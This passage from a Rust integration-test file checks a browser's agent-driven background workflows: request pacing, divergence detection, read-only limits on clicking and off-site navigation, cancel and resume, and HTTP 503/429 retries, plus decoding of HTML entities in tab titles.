    h.ok("hello", json!({"protocol": "0.1", "token": "solo"}));
    h.ok("session.export", json!({}));
    drop(h);
    open_host.quit();
    let mut host = App::launch(&["--headless", "--approval", "export-data=refuse", &login]);
    host.wait(None, "finished", 0);
    let mut h = Agent::connect(host.profile());
    h.ok("hello", json!({"protocol": "0.1", "token": "solo"}));
    assert_eq!(h.call("session.export", json!({})), Err("forbidden".into()));
    drop(h);
    host.quit();
}

/// IT-341: a title a site leaves HTML character references in (`document.title = '… &gt; …'`, as X does with a
/// post's text) shows decoded, once, in the tab and the window title. A long title stays whole in the tab and
/// is cut short for the window.
#[test]
#[ignore]
fn it341_titles_show_decoded() {
    let fx = Fixtures::start();
    let mut app = App::launch(&[&fx.url("/page?title=Start")]);
    app.wait(None, "finished", 0);
    let tab = app.state()["windows"][0]["tabs"][0]["id"].as_u64().unwrap();
    app.call(Command::Eval {
        tab: Some(tab),
        js: "document.title = 'Ann on X: \"&gt; hi &amp; bye\" &amp;gt;'; 1".into(),
    });
    app.until("the decoded title", |s| {
        s["windows"][0]["tabs"][0]["title"] == "Ann on X: \"> hi & bye\" &gt;"
    });
    assert_eq!(
        app.state()["windows"][0]["title"],
        "Ann on X: \"> hi & bye\" &gt;"
    );
    // A long title (a post's whole text): the tab keeps it, the window gets a short form (the Dock's and the
    // Window menu's entries were as wide as the screen).
    let long = "Ann on X: \"Get started with events! Just merged support, thank you all, and a lab is at the \
                address below. Not as cool as the demo though, I am afraid.\" / X";
    app.call(Command::Eval {
        tab: Some(tab),
        js: format!(
            "document.title = {}; 1",
            serde_json::to_string(long).unwrap()
        ),
    });
    app.until("the long title", |s| {
        s["windows"][0]["tabs"][0]["title"] == long
    });
    assert_eq!(
        app.state()["windows"][0]["title"],
        "Ann on X: \"Get started with events! Just merged support…"
    );
    app.quit();
}

/// IT-342: workflow++: the remaining items of a task, spawned to run in the background.
/// - A saved workflow runs for each item, a few tabs at a time, paced per origin; results come with
///   `workflow.status`, whose wait ends when the run stops running (one call, not one per item); tabs close as items
///   end; the run ends `done` with an event.
/// - A draft needs the agent's two items: they run first and must give its results. A different one stops the run
///   (`diverged`, naming the field) before the rest start, and the run doesn't resume.
/// - An item that doesn't match diverges: no new items, its tab kept; `workflow.resume` hands it back (`skipped`)
///   and finishes the rest.
/// - Read only: an `act` step (also in a sub-workflow), a state-changing address (also a `read` step's) is refused
///   before anything runs; a step that leaves the site while it runs is stopped.
/// - Cancel stops it and closes its tabs. A run goes on when its agent disconnects, is `interrupted` when the
///   browser stops (resume finishes it), and pauses when agent control is turned off.
#[test]
#[ignore]
fn it342_spawned_workflow_runs() {
    use serde_json::json;
    let fx = Fixtures::start();
    let base = fx.url("");
    let base = base.trim_end_matches('/').to_string();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    // Speculative workflows aren't there unless a connection asks for them: no such methods, and none listed.
    let mut plain = Agent::connect(app.profile());
    let said = plain.ok("hello", json!({"protocol": "0.1", "token": "batcher"}));
    let listed = |hello: &Value| {
        let methods = hello["capabilities"]["methods"].as_array().unwrap().clone();
        pw_protocol::features::SPECULATIVE_WORKFLOW_METHODS
            .iter()
            .filter(|m| methods.contains(&json!(m)))
            .count()
    };
    assert_eq!(listed(&said), 0, "{said}");
    for method in pw_protocol::features::SPECULATIVE_WORKFLOW_METHODS {
        assert_eq!(
            plain.call(method, json!({"run": "x", "items": []})),
            Err("unsupported".into()),
            "{method}"
        );
    }
    assert!(
        plain.last_error["message"]
            .as_str()
            .is_some_and(|m| m.contains("--speculative-workflows")),
        "{}",
        plain.last_error
    );
    drop(plain);
    let hello = |app: &App| {
        let mut a = Agent::connect(app.profile());
        let said = a.ok(
            "hello",
            json!({"protocol": "0.1", "token": "batcher",
                "features": [pw_protocol::features::SPECULATIVE_WORKFLOWS]}),
        );
        assert_eq!(listed(&said), 4, "{said}");
        a
    };
    let mut a = hello(&app);
    let spec = |variant: &str| {
        json!({
            "name": "wfpp-item",
            "scope": {"origin": "127.0.0.1"},
            "params": ["i"],
            "steps": [
                {"kind": "open", "url": format!("{base}/wfpp/item/{{i}}?variant={variant}")},
                {"kind": "wait", "text": "$", "timeout_ms": 3000},
                {"kind": "read", "into": "page"},
                {"kind": "result", "value": "{page}"}
            ]
        })
    };
    let items = |r: std::ops::RangeInclusive<u32>| r.map(|i| json!({"i": i})).collect::<Vec<_>>();
    let run_id = |v: Value| v["run"].as_str().unwrap().to_string();
    // Until the run stops running: status waits for that.
    let settle = |a: &mut Agent, run: &str| -> Value {
        for _ in 0..12 {
            let s = a.ok("workflow.status", json!({"run": run, "wait_ms": 10_000}));
            if !matches!(s["state"].as_str(), Some("running" | "queued")) {
                return s;
            }
        }
        panic!("the run never stopped");
    };
    let done_at_least = |a: &mut Agent, run: &str, n: u64| {
        for _ in 0..100 {
            let s = a.ok("workflow.status", json!({"run": run}));
            if s["done"].as_u64().unwrap_or(0) >= n {
                return s;
            }
            std::thread::sleep(Duration::from_millis(200));
        }
        panic!("fewer than {n} items done");
    };

    let earlier =
        serde_json::from_str::<Vec<u128>>(&ureq_get(&fx.url("/wfpp/__times?prefix=/wfpp/item/")))
            .unwrap()
            .len();
    // A saved workflow (already proven) for six items: results, pacing, tabs closed, an event.
    a.ok("workflow.save", spec(""));
    // Saved, but not proven until one of its runs went to the end: spawning it by name needs done items too.
    assert_eq!(
        a.call(
            "workflow.spawn",
            json!({"name": "wfpp-item", "items": items(1..=6)})
        ),
        Err("invalid_request".into())
    );
    let proof = a.ok(
        "workflow.run",
        json!({"name": "wfpp-item", "params": {"i": 1}}),
    );
    assert_eq!(proof["status"], "done", "{proof}");
    a.ok("page.close", json!({"page": proof["page"]}));
    let run = run_id(a.ok(
        "workflow.spawn",
        json!({"name": "wfpp-item", "items": items(1..=16)}),
    ));
    let s = settle(&mut a, &run);
    assert_eq!(s["state"], "done", "{s}");
    assert_eq!(s["done"], 16);
    for (n, item) in s["items"].as_array().unwrap().iter().enumerate() {
        let text = item["result"].as_str().unwrap_or_default();
        let i = n + 1;
        assert!(
            text.contains(&format!("Item {i}")) && text.contains(&format!("${}.00", 10 + i * 3)),
            "item {i}: {text}"
        );
    }
    // The load on the site: a burst of 6 requests may go at once, one more every 300 ms. So
    // however the loads fall, any stretch of them holds at most 6 plus one per 300 ms.
    const BURST: usize = 6;
    let paced = |times: &[u128], slack: u128, what: &str| {
        for i in 0..times.len() {
            for j in (i + BURST + 1)..times.len() {
                let least = ((j - i - BURST) as u128) * 300;
                assert!(
                    times[j] - times[i] + slack >= least,
                    "{what}: loads {i}..{j} in {} ms, at least {least}: {times:?}",
                    times[j] - times[i]
                );
            }
        }
    };
    // (The pages' request log is the process's: other tests' requests came before this one's.)
    let times: Vec<u128> =
        serde_json::from_str::<Vec<u128>>(&ureq_get(&fx.url("/wfpp/__times?prefix=/wfpp/item/")))
            .unwrap()
            .split_off(earlier);
    assert_eq!(
        times.len(),
        17,
        "the proof run's, then the run's sixteen: {times:?}"
    );
    let mut sorted = times.clone();
    sorted.sort();
    let sorted = sorted.split_off(1);
    // As the site sees them (the network adds its jitter).
    paced(&sorted, 100, "at the site");
    assert!(
        sorted[15] - sorted[0] < 15 * 300,
        "the burst is used: not one every 300 ms from the first: {sorted:?}"
    );
    // As the browser starts them, from the journal (written in the background: asked until all are there).
    let mut started: Vec<u64> = vec![];
    for _ in 0..50 {
        let journal = a.ok("journal.query", json!({}));
        started = journal["entries"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|e| e["kind"] == "action.done" && e["data"]["method"] == "page.open")
            .filter_map(|e| e["data"]["started"].as_u64())
            .collect();
        if started.len() >= 17 {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    started.sort();
    assert_eq!(started.len(), 17, "{started:?}");
    let started: Vec<u128> = started.split_off(1).into_iter().map(u128::from).collect();
    paced(&started, 5, "as started");
    assert_eq!(
        a.ok("page.list", json!({}))["pages"]
            .as_array()
            .map_or(0, Vec::len),
        0,
        "the run's tabs closed"
    );
    let events = a.ok("events.poll", json!({"since": 0})).to_string();
    assert!(events.contains("workflow.done"), "{events}");
    // What an agent hands over: the values it read on the page, not the run's whole text.
    let (r1, r2) = (
        json!({"name": "Item 1", "price": "$13.00"}),
        json!("Item 2 $16.00"),
    );
    let done = |first: Value| json!([{"params": {"i": 1}, "result": first}, {"params": {"i": 2}, "result": r2.clone()}]);

    // A draft needs the agent's two items.
    assert_eq!(
        a.call(
            "workflow.spawn",
            json!({"spec": spec(""), "items": items(3..=4)})
        ),
        Err("invalid_request".into())
    );
    assert!(
        a.last_error["message"]
            .as_str()
            .is_some_and(|m| m.contains("did by hand")),
        "{}",
        a.last_error
    );
    // They run again first; the same results go on. One status call with a wait gives the end.
    let ok = run_id(a.ok(
        "workflow.spawn",
        json!({"spec": spec(""), "done": done(r1.clone()), "items": items(3..=4)}),
    ));
    let s = a.ok("workflow.status", json!({"run": ok, "wait_ms": 30_000}));
    assert_eq!(s["state"], "done", "one call: {s}");
    assert_eq!(s["done"], 4);
    // A different result stops the run before the rest, and it doesn't go on.
    let wrong = run_id(a.ok(
        "workflow.spawn",
        json!({"spec": spec(""), "done": done(json!("something else")), "items": items(3..=4)}),
    ));
    let s = settle(&mut a, &wrong);
    assert_eq!(s["state"], "diverged", "{s}");
    assert!(
        s["items"][0]["reason"]
            .as_str()
            .is_some_and(|r| r.contains("doesn't give what you got")),
        "{s}"
    );
    // The agent's own items run together; nothing it never did starts.
    assert_eq!(
        s["items"][2]["state"], "queued",
        "the rest never started: {s}"
    );
    // Runs whose diverged items keep their tabs (asked again below: an item may still be ending).
    let mut kept_runs = vec![wrong.clone()];
    assert_eq!(
        a.call("workflow.resume", json!({"run": wrong})),
        Err("invalid_request".into())
    );
    assert!(
        a.last_error["message"]
            .as_str()
            .is_some_and(|m| m.contains("fix the workflow")),
        "{}",
        a.last_error
    );

    // An item that doesn't match (no price): diverged, no new items, its tab kept. Resume hands it back and goes on.
    let odd = run_id(a.ok(
        "workflow.spawn",
        json!({"spec": spec("odd7"), "done": done(r1.clone()), "items": items(6..=12), "tabs": 1}),
    ));
    let s = settle(&mut a, &odd);
    assert_eq!(s["state"], "diverged", "{s}");
    let seven = s["items"][3].clone();
    assert_eq!(seven["state"], "diverged", "{s}");
    assert!(seven["page"].is_string(), "its tab kept: {s}");
    assert_eq!(
        s["items"][4]["state"], "queued",
        "no new items after it: {s}"
    );
    kept_runs.push(odd.clone());
    a.ok("workflow.resume", json!({"run": odd}));
    let s = settle(&mut a, &odd);
    assert_eq!(s["state"], "done", "{s}");
    assert_eq!(s["items"][3]["state"], "skipped", "{s}");
    assert_eq!(s["done"], 8, "{s}");

    // Read only: refused before anything runs.
    let forbidden = |a: &mut Agent, spec: Value, what: &str| {
        assert_eq!(
            a.call(
                "workflow.spawn",
                json!({"spec": spec, "done": done(r1.clone()), "items": items(3..=4)})
            ),
            Err("forbidden".into()),
            "{what}"
        );
        assert!(
            a.last_error["message"]
                .as_str()
                .is_some_and(|m| m.contains(what)),
            "{what}: {}",
            a.last_error
        );
    };
    let mut act = spec("");
    act["steps"] = json!([
        {"kind": "open", "url": format!("{base}/wfpp/save/item/{{i}}")},
        {"kind": "find", "into": "b", "role": "button", "name": "Save"},
        {"kind": "act", "action": "click", "target": "b"},
        {"kind": "result", "value": "saved"}
    ]);
    forbidden(&mut a, act.clone(), "`act`");
    let mut like = spec("");
    like["steps"][0]["url"] = json!(format!("{base}/wfpp/like?id={{i}}"));
    forbidden(&mut a, like, "`like`");
    let mut read_like = spec("");
    read_like["steps"][2] =
        json!({"kind": "read", "into": "page", "url": format!("{base}/wfpp/like?id={{i}}")});
    forbidden(&mut a, read_like, "`like`");
    let mut clicker = act;
    clicker["name"] = json!("wfpp-clicker");
    a.ok("workflow.save", clicker);
    let mut with_sub = spec("");
    with_sub["steps"][2] =
        json!({"kind": "run", "workflow": "wfpp-clicker", "params": {"i": "{i}"}, "into": "page"});
    forbidden(&mut a, with_sub, "workflow `wfpp-clicker`");

    // A step that goes off the site while it runs (an address read from the page) is stopped.
    let away = format!("http://localhost:{}/wfpp/list", fx.port());
    let mut off = spec("");
    off["steps"] = json!([
        {"kind": "open", "url": format!("{base}/wfpp/item/{{i}}?to={away}")},
        {"kind": "wait", "text": "Next:", "timeout_ms": 3000},
        {"kind": "read", "into": "page"},
        {"kind": "match", "into": "next", "from": "page", "pattern": "Next: (\\S+)"},
        {"kind": "navigate", "url": "{next}"},
        {"kind": "result", "value": "{page}"}
    ]);
    let off = run_id(a.ok(
        "workflow.spawn",
        json!({"spec": off, "done": done(r1.clone()), "items": items(3..=4)}),
    ));
    let s = settle(&mut a, &off);
    // The runner reports it as the site no longer matching: diverged, its tab kept.
    assert_eq!(s["state"], "diverged", "{s}");
    assert!(
        s["items"].as_array().unwrap().iter().any(|i| i["reason"]
            .as_str()
            .is_some_and(|r| r.contains("off the run's site"))),
        "{s}"
    );
    kept_runs.push(off.clone());
    assert!(
        fx.requests_matching("/wfpp/list").is_empty(),
        "nothing reached the other site (the same server under another name)"
    );

    // An address read from a page, on the site but one that changes something: stopped before it goes out.
    let like = format!("{base}/wfpp/like?id=1");
    let mut liking = spec("");
    liking["steps"] = json!([
        {"kind": "open", "url": format!("{base}/wfpp/item/{{i}}?to={like}")},
        {"kind": "wait", "text": "Next:", "timeout_ms": 3000},
        {"kind": "read", "into": "page"},
        {"kind": "match", "into": "next", "from": "page", "pattern": "Next: (\\S+)"},
        {"kind": "navigate", "url": "{next}"},
        {"kind": "result", "value": "{page}"}
    ]);
    let liking = run_id(a.ok(
        "workflow.spawn",
        json!({"spec": liking, "done": done(r1.clone()), "items": items(3..=4)}),
    ));
    let s = settle(&mut a, &liking);
    assert_eq!(s["state"], "diverged", "{s}");
    assert!(
        s["items"]
            .as_array()
            .unwrap()
            .iter()
            .any(|i| i["reason"].as_str().is_some_and(|r| r.contains("`like`"))),
        "{s}"
    );
    kept_runs.push(liking.clone());
    assert_eq!(
        ureq_get(&fx.url("/wfpp/likes")),
        r#"{"likes":0}"#,
        "nothing liked"
    );

    // Cancel: no new items; the finished stay; every tab it opened closes.
    let slow = run_id(a.ok(
        "workflow.spawn",
        json!({"name": "wfpp-item", "items": items(1..=20), "interval_ms": 800}),
    ));
    done_at_least(&mut a, &slow, 2);
    let s = a.ok("workflow.cancel", json!({"run": slow}));
    assert_eq!(s["state"], "cancelled");
    let s = a.ok("workflow.status", json!({"run": slow}));
    let done_n = s["done"].as_u64().unwrap();
    assert!((2..20).contains(&done_n), "{s}");
    let mut open: Vec<String> = vec![];
    let mut kept_pages: Vec<String> = vec![];
    for _ in 0..50 {
        kept_pages = kept_runs
            .iter()
            .flat_map(|run| {
                a.ok("workflow.status", json!({"run": run}))["items"]
                    .as_array()
                    .unwrap()
                    .iter()
                    .filter_map(|i| i["page"].as_str().map(str::to_string))
                    .collect::<Vec<_>>()
            })
            .collect();
        kept_pages.sort();
        open = a.ok("page.list", json!({}))["pages"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|p| p["page"].as_str().map(str::to_string))
            .collect();
        open.sort();
        if open == kept_pages {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(open, kept_pages, "only the diverged items' tabs are left");

    // The agent going away: the run goes on.
    let long = run_id(a.ok(
        "workflow.spawn",
        json!({"name": "wfpp-item", "items": items(1..=8), "interval_ms": 700, "tabs": 1}),
    ));
    let before = done_at_least(&mut a, &long, 1)["done"].as_u64().unwrap();
    drop(a);
    std::thread::sleep(Duration::from_millis(2500));
    let mut a = hello(&app);
    let s = a.ok("workflow.status", json!({"run": long}));
    assert!(s["done"].as_u64().unwrap() > before, "it went on: {s}");
    // The browser stopping: interrupted, then resumed to the end.
    drop(a);
    let profile = app.kill_keep_profile();
    let mut app = App::launch_in(profile, &["--control"]);
    app.wait(None, "finished", 0);
    let mut a = hello(&app);
    let s = a.ok("workflow.status", json!({"run": long}));
    assert_eq!(s["state"], "interrupted", "{s}");
    a.ok("workflow.resume", json!({"run": long}));
    let s = settle(&mut a, &long);
    assert_eq!(s["state"], "done", "{s}");
    assert_eq!(s["done"], 8);

    // Agent control turned off: the run pauses (the item under way ends first); resume finishes it.
    let paused = run_id(a.ok(
        "workflow.spawn",
        json!({"name": "wfpp-item", "items": items(1..=6), "interval_ms": 700, "tabs": 1}),
    ));
    done_at_least(&mut a, &paused, 1);
    drop(a);
    let toggle = |app: &mut App| {
        app.call(Command::MenuAction {
            selector: "toggleAgentControl:".into(),
        })
    };
    toggle(&mut app);
    std::thread::sleep(Duration::from_millis(2000));
    toggle(&mut app);
    let mut a = hello(&app);
    let s = settle(&mut a, &paused);
    assert_eq!(s["state"], "paused", "{s}");
    assert!(s["done"].as_u64().unwrap() < 6, "{s}");
    a.ok("workflow.resume", json!({"run": paused}));
    let s = settle(&mut a, &paused);
    assert_eq!(s["state"], "done", "{s}");
    drop(a);
    app.quit();
}

/// IT-343: workflow++ through MCP: `spawn_workflow` hands items to a background run; the agent's next answer after
/// the run stopped carries one line saying so (once); `background_run` waits for the end in one call and gives the
/// results; a draft without the agent's own items is refused; `action: cancel` stops a run.
#[test]
#[ignore]
fn it343_background_runs_through_mcp() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let base = fx.url("");
    let base = base.trim_end_matches('/').to_string();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        // As `purowser-mcp --speculative-workflows` starts it.
        let client = pw_mcp::client::Client::new(socket, "it343")
            .with_feature(pw_protocol::features::SPECULATIVE_WORKFLOWS);
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut call = |name: &str, arguments: Value| -> (String, bool) {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call",
            "params": {"name": name, "arguments": arguments}});
        writeln!(in_tx, "{msg}").unwrap();
        loop {
            let mut line = String::new();
            out.read_line(&mut line).unwrap();
            let v: Value = serde_json::from_str(&line).unwrap();
            if v["id"] == id {
                let r = &v["result"];
                return (
                    r["content"][0]["text"]
                        .as_str()
                        .unwrap_or_default()
                        .to_string(),
                    r["isError"] == true,
                );
            }
        }
    };
    let spec = json!({
        "name": "wfpp-item",
        "scope": {"origin": "127.0.0.1"},
        "params": ["i"],
        "steps": [
            {"kind": "open", "url": format!("{base}/wfpp/item/{{i}}")},
            {"kind": "wait", "text": "$", "timeout_ms": 3000},
            {"kind": "read", "into": "page"},
            {"kind": "result", "value": "{page}"}
        ]
    });
    let (text, err) = call("save_workflow", spec.clone());
    assert!(!err, "{text}");
    let (text, err) = call(
        "run_workflow",
        json!({"name": "wfpp-item", "params": {"i": 1}}),
    );
    assert!(!err && text.contains("\"done\""), "proven by a run: {text}");
    let items: Vec<Value> = (1..=4).map(|i| json!({"i": i})).collect();
    let (text, err) = call(
        "spawn_workflow",
        json!({"name": "wfpp-item", "items": items}),
    );
    assert!(!err && text.starts_with("background run "), "{text}");
    let run = text["background run ".len()..]
        .split(':')
        .next()
        .unwrap()
        .to_string();

    // The next answer after it stopped says so, once.
    let line = format!("background run {run} done: 4/4 done");
    let mut said = false;
    for _ in 0..60 {
        let (text, _) = call("list_pages", json!({}));
        if text.contains(&line) {
            said = true;
            break;
        }
        std::thread::sleep(Duration::from_millis(300));
    }
    assert!(said, "never told: {line}");
    let (text, _) = call("list_pages", json!({}));
    assert!(!text.contains("background run"), "said once: {text}");

    // One call with wait gives the end and the results.
    let (text, err) = call("background_run", json!({"run": run, "wait": true}));
    assert!(!err, "{text}");
    let s: Value = serde_json::from_str(&text).unwrap();
    assert_eq!(s["state"], "done", "{s}");
    let results: Vec<&str> = s["items"]
        .as_array()
        .unwrap()
        .iter()
        .map(|i| i["result"].as_str().unwrap_or_default())
        .collect();
    assert!(results[3].contains("Item 4"), "{results:?}");

    // A draft whose done items are what the agent read through MCP: the price it saw on each page.
    let mut seen = vec![];
    for i in 1..=2 {
        let (text, err) = call(
            "open_page",
            json!({"url": format!("{base}/wfpp/item/{i}"), "then": "read"}),
        );
        assert!(!err, "{text}");
        // The second page of one kind brings the suggestion (once).
        assert_eq!(
            text.contains("a second page like") && text.contains("spawn_workflow"),
            i == 2,
            "{text}"
        );
        let price = text
            .split_whitespace()
            .find(|w| w.starts_with('$'))
            .unwrap_or_else(|| panic!("no price shown: {text}"))
            .to_string();
        seen.push(json!({"params": {"i": i}, "result": {"price": price}}));
    }
    let (text, err) = call(
        "spawn_workflow",
        json!({"spec": spec, "done": seen, "items": [{"i": 3}]}),
    );
    assert!(!err, "{text}");
    let draft = text["background run ".len()..]
        .split(':')
        .next()
        .unwrap()
        .to_string();
    let (text, _) = call("background_run", json!({"run": draft, "wait": true}));
    let s: Value = serde_json::from_str(&text).unwrap();
    assert_eq!(
        s["state"], "done",
        "what the agent saw is in the results: {s}"
    );

    // The items from the list page: its links like the agent's two, in order, the two left out.
    let (text, err) = call(
        "open_page",
        json!({"url": format!("{base}/wfpp/list?n=6&variant=")}),
    );
    assert!(!err, "{text}");
    let list = text
        .split_whitespace()
        .find(|w| w.starts_with("p1."))
        .unwrap_or_else(|| panic!("no page id: {text}"))
        .trim_end_matches([',', ':', ')'])
        .to_string();
    let by_url = json!({
        "name": "wfpp-by-url",
        "scope": {"origin": "127.0.0.1"},
        "params": ["url"],
        "steps": [
            {"kind": "open", "url": "{url}"},
            {"kind": "wait", "text": "$", "timeout_ms": 3000},
            {"kind": "read", "into": "page"},
            {"kind": "result", "value": "{page}"}
        ]
    });
    let two = json!([
        {"params": {"url": format!("{base}/wfpp/item/1?variant=")}, "result": "Item 1"},
        {"params": {"url": format!("{base}/wfpp/item/2?variant=")}, "result": "Item 2"}
    ]);
    let (text, err) = call(
        "spawn_workflow",
        json!({"spec": by_url, "done": two, "items_from": list}),
    );
    assert!(!err, "{text}");
    assert!(
        text.contains(": 6 items (4 from")
            && text.contains("/wfpp/item/{…}?variant=")
            && text.contains("first ")
            && text.contains("/wfpp/item/3?variant=, last ")
            && text.contains("/wfpp/item/6?variant="),
        "{text}"
    );
    let from = text["background run ".len()..]
        .split(':')
        .next()
        .unwrap()
        .to_string();
    let (text, _) = call("background_run", json!({"run": from, "wait": true}));
    let s: Value = serde_json::from_str(&text).unwrap();
    assert_eq!(s["state"], "done", "{s}");
    assert!(
        s["items"][5]["result"]
            .as_str()
            .unwrap_or_default()
            .contains("Item 6"),
        "{s}"
    );
    // A list over two pages: the items come from both, in the pages' order.
    let (text, err) = call(
        "open_page",
        json!({"url": format!("{base}/wfpp/list?n=3&from=7&variant=")}),
    );
    assert!(!err, "{text}");
    let second = text
        .split_whitespace()
        .find(|w| w.starts_with("p1."))
        .unwrap_or_else(|| panic!("no page id: {text}"))
        .trim_end_matches([',', ':', ')'])
        .to_string();
    let (text, err) = call(
        "spawn_workflow",
        json!({"spec": by_url, "done": two, "items_from": [list, second], "wait": true}),
    );
    assert!(!err, "{text}");
    let s: Value = serde_json::from_str(&text).unwrap();
    assert_eq!(s["state"], "done", "{s}");
    assert_eq!(
        s["total"], 9,
        "items 3..6 and 7..9, after the agent's two: {s}"
    );
    assert!(
        s["items"][8]["result"]
            .as_str()
            .unwrap_or_default()
            .contains("Item 9"),
        "{s}"
    );
    assert!(
        s["items_from"]
            .as_str()
            .is_some_and(|n| n.starts_with("7 from")),
        "{s}"
    );

    // Done URLs that aren't links on the page: refused.
    let elsewhere = json!([
        {"params": {"url": format!("{base}/wfpp/item/101?variant=")}, "result": "Item 101"},
        {"params": {"url": format!("{base}/wfpp/item/102?variant=")}, "result": "Item 102"}
    ]);
    let (text, err) = call(
        "spawn_workflow",
        json!({"spec": by_url, "done": elsewhere, "items_from": list}),
    );
    assert!(err && text.contains("aren't both links"), "{text}");

    // A draft without the agent's own items is refused.
    let (text, err) = call("spawn_workflow", json!({"spec": spec, "items": [{"i": 5}]}));
    assert!(err && text.contains("did by hand"), "{text}");

    // Cancel.
    let items: Vec<Value> = (1..=20).map(|i| json!({"i": i})).collect();
    let (text, _) = call(
        "spawn_workflow",
        json!({"name": "wfpp-item", "items": items}),
    );
    let run = text["background run ".len()..]
        .split(':')
        .next()
        .unwrap()
        .to_string();
    let (text, err) = call("background_run", json!({"run": run, "action": "cancel"}));
    assert!(!err, "{text}");
    let s: Value = serde_json::from_str(&text).unwrap();
    assert_eq!(s["state"], "cancelled", "{s}");
    let (text, _) = call("list_pages", json!({}));
    assert!(
        !text.contains("background run"),
        "a cancelled run seen by the agent isn't told again: {text}"
    );
    app.quit();
}

/// IT-344: a page's own answer: `page.open` gives its HTTP status; a workflow's page that answers 503 is
/// opened again after the site's `Retry-After` (at most twice), then waits for its caller; a 429 waits for its caller
/// at once; a 4xx answer and a 200 error page ("Not found") diverge. Checked through spawned runs.
#[test]
#[ignore]
fn it344_page_answers_in_workflows() {
    use serde_json::json;
    let fx = Fixtures::start();
    let base = fx.url("");
    let base = base.trim_end_matches('/').to_string();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok(
        "hello",
        json!({"protocol": "0.1", "token": "answers",
            "features": [pw_protocol::features::SPECULATIVE_WORKFLOWS]}),
    );

    // The status comes with the page.
    let ok = a.ok("page.open", json!({"url": fx.url("/wfpp/item/1")}));
    assert_eq!(ok["status"], 200, "{ok}");
    let busy = a.ok(
        "page.open",
        json!({"url": fx.url("/wfpp/busy/item/1?fail=9&k=open")}),
    );
    assert_eq!(busy["status"], 503, "{busy}");
    assert_eq!(busy["retry_after_s"], 1, "{busy}");
    for p in [&ok, &busy] {
        a.ok("page.close", json!({"page": p["page"]}));
    }

    let specs = std::cell::RefCell::new(std::collections::HashMap::<String, Value>::new());
    let save = |a: &mut Agent, name: &str, url: String| {
        let spec = json!({
            "name": name,
            "scope": {"origin": "127.0.0.1"},
            "params": ["i"],
            "steps": [
                {"kind": "open", "url": url},
                {"kind": "read", "into": "page"},
                {"kind": "result", "value": "{page}"}
            ]
        });
        a.ok("workflow.save", spec.clone());
        specs.borrow_mut().insert(name.to_string(), spec);
    };
    // The agent's two items, as it read them by hand, then the rest.
    let done =
        json!([{"params": {"i": 1}, "result": "Item 1"}, {"params": {"i": 2}, "result": "Item 2"}]);
    let spawn = |a: &mut Agent, name: &str, items: Vec<Value>| -> Value {
        let spec = specs.borrow()[name].clone();
        let run = a.ok(
            "workflow.spawn",
            json!({"spec": spec, "done": done.clone(), "items": items}),
        )["run"]
            .clone();
        for _ in 0..12 {
            let s = a.ok("workflow.status", json!({"run": run, "wait_ms": 10_000}));
            // The agent's own items run together: one may still be ending when the run has stopped.
            let busy = s["items"]
                .as_array()
                .unwrap()
                .iter()
                .any(|i| i["state"] == "running");
            if !matches!(s["state"].as_str(), Some("running" | "queued")) && !busy {
                return s;
            }
            if busy {
                std::thread::sleep(Duration::from_millis(100));
            }
        }
        panic!("the run never stopped");
    };
    let items = |r: std::ops::RangeInclusive<u32>| r.map(|i| json!({"i": i})).collect::<Vec<_>>();

    // 503 once per item: opened again after Retry-After (1 s), and done.
    save(
        &mut a,
        "wfpp-busy",
        format!("{base}/wfpp/busy/item/{{i}}?fail=1&k=once"),
    );
    let s = spawn(&mut a, "wfpp-busy", items(3..=3));
    assert_eq!(s["state"], "done", "{s}");
    assert!(
        s["items"][1]["result"].as_str().unwrap().contains("Item 2"),
        "{s}"
    );
    let times: Vec<u128> =
        serde_json::from_str(&ureq_get(&fx.url("/wfpp/__times?prefix=/wfpp/busy/item/1"))).unwrap();
    // Two from the run (the 503, then the item), after the one page.open above.
    assert_eq!(times.len(), 3, "{times:?}");
    assert!(
        times[2] - times[1] >= 950,
        "waited the site's Retry-After: {times:?}"
    );

    // (Each case starts at the usual pace: a refusal slows the fixture's origin down for the ones after it.)
    app.call(Command::ForgetRefusals);
    // 503 every time: three tries, then it waits for its caller.
    save(
        &mut a,
        "wfpp-down",
        format!("{base}/wfpp/busy/item/{{i}}?fail=9&k=down"),
    );
    let s = spawn(&mut a, "wfpp-down", items(1..=1));
    assert_eq!(s["state"], "needs_input", "{s}");
    assert!(
        s["items"][0]["reason"]
            .as_str()
            .is_some_and(|r| r.contains("503")),
        "{s}"
    );
    let tries: Vec<u128> =
        serde_json::from_str(&ureq_get(&fx.url("/wfpp/__times?prefix=/wfpp/busy/item/1"))).unwrap();
    assert_eq!(tries.len(), 3 + 3, "three tries: {tries:?}");

    app.call(Command::ForgetRefusals);
    // 429 every time: asked for again twice, each time after the wait the site named and at a slower pace for its
    // origin; then it waits for its caller.
    save(
        &mut a,
        "wfpp-limited",
        format!("{base}/wfpp/limited/item/{{i}}?max=0"),
    );
    let s = spawn(&mut a, "wfpp-limited", items(1..=3));
    assert_eq!(s["state"], "needs_input", "{s}");
    assert!(
        s["items"][0]["reason"]
            .as_str()
            .is_some_and(|r| r.contains("429")),
        "{s}"
    );
    let limited: Vec<u128> = serde_json::from_str(&ureq_get(
        &fx.url("/wfpp/__times?prefix=/wfpp/limited/item/1"),
    ))
    .unwrap();
    assert_eq!(limited.len(), 3, "three tries for the item: {limited:?}");
    assert!(
        limited[1] - limited[0] >= 950 && limited[2] - limited[1] >= 950,
        "each after the site's Retry-After: {limited:?}"
    );

    app.call(Command::ForgetRefusals);
    // A 404 answer, and a 200 page that says "Not found": diverged.
    save(
        &mut a,
        "wfpp-plain",
